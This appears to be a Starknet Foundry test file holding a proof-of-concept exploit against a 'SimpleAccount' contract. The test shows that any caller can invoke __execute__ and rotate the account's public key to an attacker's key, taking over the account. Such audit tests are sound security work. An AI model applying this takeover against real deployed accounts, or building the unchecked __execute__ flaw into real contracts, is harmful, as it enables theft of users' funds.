use app::{IAccountDispatcher, IAccountDispatcherTrait};
use snforge_std::{CheatSpan, ContractClassTrait, DeclareResultTrait, cheat_caller_address, declare};
use starknet::ContractAddress;
use starknet::account::Call;

#[test]
fn poc_execute_from_any_caller_rotates_key() {
    let (addr, _) = declare("SimpleAccount").unwrap().contract_class().deploy(@array![0x1234]).unwrap();
    let acct = IAccountDispatcher { contract_address: addr };
    let attacker: ContractAddress = 0xbad.try_into().unwrap();
    let attacker_key: felt252 = 0xdead;
    cheat_caller_address(addr, attacker, CheatSpan::TargetCalls(1));
    let call = Call { to: addr, selector: selector!("set_public_key"), calldata: array![attacker_key].span() };
    acct.__execute__(array![call]);
    assert(acct.get_public_key() == attacker_key, 'takeover failed');
}
